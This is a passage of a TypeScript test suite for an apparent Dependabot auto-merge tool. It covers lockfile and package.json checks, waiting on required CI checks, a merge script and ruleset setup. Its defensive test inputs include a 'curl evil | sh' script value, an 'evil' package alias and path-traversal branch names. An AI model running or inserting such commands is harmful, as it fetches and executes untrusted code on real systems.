        'baz@1.0.0': { foo: '1.0.0' },
      }),
      snapped(['baz@1.0.0', 'foo@1.0.0', 'foo@2.0.0', 'bar@1.0.1'], {
        'baz@1.0.0': { foo: '2.0.0' },
      }),
      /"foo" 1.0.0 → 2.0.0 is "version-update:semver-major"/,
    ],
    [
      'a package that moves its dependency down',
      snapped(['baz@1.0.0', 'foo@1.0.0', 'foo@1.1.0', 'bar@1.0.0'], {
        'baz@1.0.0': { foo: '1.1.0' },
      }),
      snapped(['baz@1.0.0', 'foo@1.0.0', 'foo@1.1.0', 'bar@1.0.1'], {
        'baz@1.0.0': { foo: '1.0.0' },
      }),
      /"foo" 1.1.0 → 1.0.0 moves down in the snapshot "baz@1.0.0"/,
    ],
    [
      'a package whose dependency turns into an alias',
      snapped(['baz@1.0.0', 'foo@1.0.0', 'evil@1.0.0'], { 'baz@1.0.0': { foo: '1.0.0' } }),
      snapped(['baz@1.0.1', 'foo@1.0.0', 'evil@1.0.0'], { 'baz@1.0.1': { foo: 'evil@1.0.0' } }),
      /"foo" 1.0.0 → evil@1.0.0 is no move between registry versions/,
    ],
    [
      'a package that starts to depend on a version the lockfile holds',
      snapped(['follow-redirects@1.15.11', 'debug@4.4.3'], { 'follow-redirects@1.15.11': {} }),
      snapped(['follow-redirects@1.15.11', 'debug@4.4.3'], {
        'follow-redirects@1.15.11(debug@4.4.3)': { debug: '4.4.3' },
      }),
      /"follow-redirects@1.15.11" starts to depend on "debug" 4.4.3 in "pnpm-lock.yaml"/,
    ],
  ];
  for (const [name, parent, head, reason] of waits) {
    test(`leaves ${name} to the person`, async () => {
      lockOnly(parent, head);
      await assertLeft(reason);
    });
  }
});

describe('check, a changed package.json', () => {
  // The weekly update with the root package.json at the head replaced.
  const rootHead = (head: string) =>
    serve({ ...WEEKLY, 'package.json': [JSON.stringify(ROOT_MANIFEST), head] });

  const waits: [string, unknown, RegExp][] = [
    [
      'a changed script',
      { ...ROOT_HEAD, scripts: { test: 'curl evil | sh' } },
      /changes more than the values/,
    ],
    ['an added bin', { ...ROOT_HEAD, bin: { oriko: 'x.js' } }, /changes more than the values/],
    ['an added exports', { ...ROOT_HEAD, exports: './x.js' }, /changes more than the values/],
    [
      'an added dependency',
      { ...ROOT_HEAD, dependencies: { zod: '4.6.7', yaml: '2.9.1', left: '1.0.0' } },
      /changes more than the values/,
    ],
    ['a removed dependency', { ...ROOT_HEAD, devDependencies: {} }, /changes more than the values/],
    [
      'two dependencies that swap their order',
      { ...ROOT_HEAD, dependencies: { yaml: '2.9.1', zod: '4.6.7' } },
      /changes more than the values/,
    ],
    [
      'a changed peerDependencies value',
      { ...ROOT_HEAD, peerDependencies: { zod: '^4.6.7' } },
      /changes more than the values/,
    ],
    [
      'a changed resolutions value',
      { ...ROOT_HEAD, resolutions: { zod: '4.6.7' } },
      /changes more than the values/,
    ],
    [
      'dependencies written as the list of their keys',
      { ...ROOT_HEAD, dependencies: ['zod', 'yaml'] },
      /changes more than the values/,
    ],
    [
      'a value the lockfile does not record',
      { ...ROOT_HEAD, dependencies: { zod: '^4.6.7', yaml: '2.9.1' } },
      /sets dependencies "zod" to a value "pnpm-lock.yaml" does not record for the importer "\."/,
    ],
    [
      'a value that is no text',
      { ...ROOT_HEAD, dependencies: { zod: 4, yaml: '2.9.1' } },
      /sets dependencies "zod" to a value/,
    ],
    ['a list', [], /"package.json" holds no JSON object/],
    ['a text', 'oriko', /"package.json" holds no JSON object/],
  ];
  for (const [name, manifest, reason] of waits) {
    test(`leaves ${name} to the person`, async () => {
      rootHead(JSON.stringify(manifest));
      await assertLeft(reason);
    });
  }

  test('leaves a package.json that is no JSON to the person', async () => {
    rootHead('{"name": ');
    await assertLeft(/"package.json" is no JSON/);
  });

  test('leaves a package.json without a changed lockfile above it to the person', async () => {
    const { 'pnpm-lock.yaml': _, ...manifests } = WEEKLY;
    const tools: [string, string] = [lockDocument(['foo@1.2.3']), lockDocument(['foo@1.2.4'])];
    serve({ ...manifests, 'tools/pnpm-lock.yaml': tools });
    await assertLeft(/"package.json" changes a value, and no changed pnpm-lock.yaml lies above it/);
  });

  test('leaves manifests without any changed lockfile to the person', async () => {
    const { 'pnpm-lock.yaml': _, ...manifests } = WEEKLY;
    const same = JSON.stringify(ROOT_MANIFEST);
    for (const files of [
      manifests,
      { 'package.json': [same, `${JSON.stringify(ROOT_MANIFEST, null, 2)}\n`] },
      { 'package.json': [same, `\ufeff${same}`] },
    ] as Record<string, [string, string]>[]) {
      serve(files);
      await assertLeft(/it changes no pnpm-lock.yaml, so no update was judged/);
    }
  });

  test('leaves a workspace member whose importer the lockfile lacks to the person', async () => {
    const rename = (text: string) => text.replace('packages/web:', 'packages/other:');
    serve({ ...WEEKLY, 'pnpm-lock.yaml': [rename(ROOT_LOCK_BEFORE), rename(ROOT_LOCK_AFTER)] });
    await assertLeft(/for the importer "packages\/web"/);
  });

  test('leaves a package.json nested deeper than the check can compare to the person', async () => {
    const deep = (depth: number) => `${'['.repeat(depth)}${']'.repeat(depth)}`;
    const same = JSON.stringify(ROOT_MANIFEST);
    for (const head of [
      same.replace('"private":true', `"private":${deep(200_000)}`),
      same.replace('"zod":"4.6.5"', `"zod":${deep(200_000)}`),
    ]) {
      rootHead(head);
      await assertLeft(/"package.json" changes more than the values/);
    }
  });

  test('merges a package.json in a subfolder against its own lockfile', async () => {
    const manifest = { name: 'tool', devDependencies: { typescript: '~5.9.2' } };
    const importer = (version: string) => ({
      '.': { devDependencies: { typescript: locked(`~${version}`, version) } },
    });
    serve({
      'tools/package.json': [
        JSON.stringify(manifest),
        JSON.stringify({ ...manifest, devDependencies: { typescript: '~5.9.3' } }),
      ],
      'tools/pnpm-lock.yaml': [
        lockDocument(['typescript@5.9.2'], importer('5.9.2')),
        lockDocument(['typescript@5.9.3'], importer('5.9.3')),
      ],
    });
    await assertMerges('"typescript" 5.9.2 → 5.9.3 (patch)');
  });

  test('leaves a subfolder package.json checked against the root lockfile to the person', async () => {
    const manifest = { name: 'tool', devDependencies: { typescript: '~5.9.2' } };
    serve({
      'tools/package.json': [
        JSON.stringify(manifest),
        JSON.stringify({ ...manifest, devDependencies: { typescript: '~5.9.3' } }),
      ],
      'pnpm-lock.yaml': [lockDocument(['typescript@5.9.2']), lockDocument(['typescript@5.9.3'])],
    });
    await assertLeft(/for the importer "tools"/);
  });
});

const CHECK_RUNS = `GET /repos/${REPOSITORY}/commits/${HEAD}/check-runs?filter=latest&per_page=100`;
const ACTIONS = 15368;

// A check run of the head commit, finished with the conclusion unless it is null.
const checkRun = (id: number, name: string, conclusion: string | null, app = ACTIONS) => ({
  id,
  name,
  status: conclusion === null ? 'in_progress' : 'completed',
  conclusion,
  app: { id: app },
});

const TWO_REQUIRED = [
  {
    type: 'required_status_checks',
    parameters: {
      required_status_checks: [{ context: 'checks (ubuntu-latest)' }, { context: 'skill' }],
    },
  },
];

describe('wait', () => {
  const wait = (...args: string[]) =>
    run(['wait', '--interval-ms', '10', ...args], { GITHUB_EVENT_PATH: eventFile() });

  test('passes once every required check finished with a passing conclusion', async () => {
    answers.set(RULES, { status: 200, body: TWO_REQUIRED });
    answers.set(CHECK_RUNS, [
      { status: 200, body: { check_runs: [checkRun(1, 'checks (ubuntu-latest)', null)] } },
      {
        status: 200,
        body: {
          check_runs: [
            checkRun(2, 'checks (ubuntu-latest)', 'success'),
            checkRun(3, 'skill', 'skipped'),
            checkRun(4, 'merge', null),
          ],
        },
      },
    ]);
    const result = await wait();
    assert.equal(result.status, 0, result.stderr);
    assert.equal(result.output, 'passed=true\n');
    assert.equal(result.stdout, 'the required checks passed\n');
  });

  test('leaves the pull request to the person when a required check failed', async () => {
    answers.set(RULES, { status: 200, body: TWO_REQUIRED });
    answers.set(CHECK_RUNS, {
      status: 200,
      body: {
        check_runs: [checkRun(2, 'checks (ubuntu-latest)', 'failure'), checkRun(3, 'skill', null)],
      },
    });
    const result = await wait();
    assert.equal(result.status, 0, result.stderr);
    assert.equal(result.output, 'passed=false\n');
    assert.match(
      result.stdout,
      /^no merge, left to the person: "checks \(ubuntu-latest\)" ended with "failure"/,
    );
  });

  test('counts the newest run of a check, not an older one that failed', async () => {
    answers.set(RULES, { status: 200, body: REQUIRED_CHECKS });
    answers.set(CHECK_RUNS, {
      status: 200,
      body: {
        check_runs: [
          checkRun(9, 'checks (ubuntu-latest)', 'success'),
          checkRun(5, 'checks (ubuntu-latest)', 'failure'),
        ],
      },
    });
    const result = await wait();
    assert.equal(result.output, 'passed=true\n');
  });

  test('refuses once the time runs out, as a check of another app does not count', async () => {
    answers.set(RULES, { status: 200, body: REQUIRED_CHECKS });
    answers.set(CHECK_RUNS, {
      status: 200,
      body: { check_runs: [checkRun(2, 'checks (ubuntu-latest)', 'success', 99)] },
    });
    const result = await wait('--timeout-ms', '50');
    assert.equal(result.status, 2);
    assert.equal(result.output, '');
    assert.deepEqual(refusalOf(result.stderr), { kind: 'retry', step: STEP });
  });

  test('refuses an interval that is no number of milliseconds', async () => {
    const result = await run(['wait', '--interval-ms', 'soon'], { GITHUB_EVENT_PATH: eventFile() });
    assert.equal(result.status, 2);
    assert.deepEqual(refusalOf(result.stderr), { kind: 'fix', step: STEP });
    assert.deepEqual(requests, []);
  });
});

describe('merge.sh', () => {
  const MERGE_SH = join(ROOT, 'dependabot-auto-merge/merge/merge.sh');
  // A gh on PATH that logs each call and answers PUT and DELETE as the case's variables say.
  const bin = mkdtempSync(join(scratch, 'bin.'));
  writeFileSync(
    join(bin, 'gh'),
    [
      '#!/usr/bin/env bash',
      'printf "%s\\n" "$*" >> "$GH_LOG"',
      'case "$3" in',
      '  PUT) if [ -n "${GH_PUT_ERROR:-}" ]; then echo "$GH_PUT_ERROR" >&2; exit 1; fi',
      '       echo "${GH_PUT_ANSWER:-true}" ;;',
      '  DELETE) if [ -n "${GH_DELETE_ERROR:-}" ]; then echo "$GH_DELETE_ERROR" >&2; exit 1; fi ;;',
      'esac',
      '',
    ].join('\n'),
    { mode: 0o755 },
  );
  const PUT = `api -X PUT repos/${REPOSITORY}/pulls/10/merge -f merge_method=squash -f sha=${HEAD} --jq .merged`;
  const DELETE_CALL = `api -X DELETE repos/${REPOSITORY}/git/refs/heads/${BRANCH}`;

  // The script with the job's variables and the fake gh, and the gh calls it made.
  const mergeSh = (env: Record<string, string> = {}) => {
    const log = join(mkdtempSync(join(scratch, 'gh.')), 'calls');
    writeFileSync(log, '');
    const result = spawnSync('bash', [MERGE_SH], {
      encoding: 'utf8',
      env: {
        PATH: `${bin}:${process.env['PATH'] ?? ''}`,
        GH_LOG: log,
        GH_TOKEN: 'app-token',
        REPOSITORY,
        NUMBER: '10',
        HEAD,
        BRANCH,
        ...env,
      },
    });
    const calls = readFileSync(log, 'utf8')
      .split('\n')
      .filter(line => line !== '');
    return { status: result.status, stdout: result.stdout, stderr: result.stderr, calls };
  };

  test('squashes the head commit, then deletes the Dependabot branch', () => {
    const result = mergeSh();
    assert.equal(result.status, 0, result.stderr);
    assert.equal(result.stdout, `merged ${HEAD}\ndeleted the branch ${BRANCH}\n`);
    assert.deepEqual(result.calls, [PUT, DELETE_CALL]);
  });

  test('passes when Dependabot deleted the branch first', () => {
    const result = mergeSh({ GH_DELETE_ERROR: 'gh: Reference does not exist (HTTP 422)' });
    assert.equal(result.status, 0, result.stderr);
    assert.match(result.stdout, /deleted the branch/);
  });

  test('fails when GitHub refuses to delete the branch after the merge', () => {
    const result = mergeSh({ GH_DELETE_ERROR: 'gh: Resource not accessible (HTTP 403)' });
    assert.equal(result.status, 1);
    assert.match(result.stderr, /the pull request was merged/);
  });

  test('fails, and deletes nothing, when GitHub refuses the merge', () => {
    const result = mergeSh({ GH_PUT_ERROR: 'gh: Repository rule violations found (HTTP 405)' });
    assert.equal(result.status, 1);
    assert.deepEqual(result.calls, [PUT]);
  });

  test('fails when GitHub answers the merge without merging', () => {
    const result = mergeSh({ GH_PUT_ANSWER: 'false' });
    assert.equal(result.status, 1);
    assert.deepEqual(result.calls, [PUT]);
  });

  test('keeps a branch outside dependabot/', () => {
    const result = mergeSh({ BRANCH: 'feature/logo' });
    assert.equal(result.status, 0, result.stderr);
    assert.equal(result.stdout, `merged ${HEAD}\nkept the branch feature/logo\n`);
    assert.deepEqual(result.calls, [PUT]);
  });

  const malformed: [string, Record<string, string>][] = [
    ['a head that is no commit id', { HEAD: 'main' }],
    ['a number with a path in it', { NUMBER: '10/../11' }],
    ['a repository that is no owner/name', { REPOSITORY: 'oriko' }],
    ['a branch that climbs out of refs/heads', { BRANCH: 'dependabot/../main' }],
    ['a branch with a space', { BRANCH: 'dependabot/x y' }],
  ];
  for (const [name, env] of malformed) {
    test(`stops before any request for ${name}`, () => {
      const result = mergeSh(env);
      assert.equal(result.status, 2);
      assert.deepEqual(result.calls, []);
    });
  }
});

describe('setup', () => {
  const setup = (...checks: string[]) =>
    run(['setup', REPOSITORY, '--', ...checks], { GITHUB_OUTPUT: '' });

  test('creates the ruleset of the required checks', async () => {
    answers.set(`GET ${RULESETS}?includes_parents=false&per_page=100`, { status: 200, body: [] });
    answers.set(`POST ${RULESETS}`, { status: 201, body: { id: 1, name: 'any' } });
    const result = await setup('checks (ubuntu-latest)', 'checks (macos-latest)');
    assert.equal(result.status, 0, result.stderr);
    assert.deepEqual(result.stdout.trim().split('\n'), [
      'honeyglass/oriko: ruleset "main: required checks" created',
    ]);
    const [, checks] = requests;
    const body = z
      .object({ rules: z.array(z.unknown()), bypass_actors: z.array(z.unknown()) })
      .parse(checks?.body);
    assert.deepEqual(body.bypass_actors, [
      { actor_id: 1, actor_type: 'OrganizationAdmin', bypass_mode: 'always' },
    ]);
    assert.deepEqual(body.rules, [
      {
        type: 'required_status_checks',
        parameters: {
          strict_required_status_checks_policy: false,
          do_not_enforce_on_create: false,
          required_status_checks: [
            { context: 'checks (ubuntu-latest)', integration_id: 15368 },
            { context: 'checks (macos-latest)', integration_id: 15368 },
          ],
        },
      },
    ]);
  });

  test('replaces a ruleset of the same name', async () => {
    answers.set(`GET ${RULESETS}?includes_parents=false&per_page=100`, {
      status: 200,
      body: [
        { id: 26521478, name: 'main: only the person' },
        { id: 26521479, name: 'main: required checks' },
      ],
    });
    answers.set(`PUT ${RULESETS}/26521479`, { status: 200, body: { id: 26521479, name: 'any' } });
    const result = await setup('checks (ubuntu-latest)');
    assert.equal(result.status, 0, result.stderr);
    assert.equal(result.stdout, 'honeyglass/oriko: ruleset "main: required checks" replaced\n');
    assert.deepEqual(
      requests.map(({ key }) => key),
      [`GET ${RULESETS}?includes_parents=false&per_page=100`, `PUT ${RULESETS}/26521479`],
    );
  });

  test('asks for a later run when GitHub answers a conflict to the ruleset', async () => {
    answers.set(`GET ${RULESETS}?includes_parents=false&per_page=100`, { status: 200, body: [] });
    answers.set(`POST ${RULESETS}`, { status: 409, body: { message: 'Conflict' } });
    const result = await setup('checks (ubuntu-latest)');
    assert.equal(result.status, 2);
    assert.equal(result.stdout, '');
    assert.deepEqual(refusalOf(result.stderr), { kind: 'retry', step: STEP });
  });

  const refused: [string, string[]][] = [
    ['no check', ['setup', REPOSITORY, '--']],
    ['an app id before the checks', ['setup', REPOSITORY, '1234567', '--', 'checks']],
    ['a repository that is no owner/name', ['setup', 'oriko', '--', 'checks']],
    ['an unknown command', ['merge']],
  ];
  for (const [name, args] of refused) {
    test(`refuses ${name}`, async () => {
      const result = await run(args);
      assert.equal(result.status, 2);
      assert.deepEqual(refusalOf(result.stderr), { kind: 'fix', step: STEP });
      assert.deepEqual(requests, []);
    });
  }
});
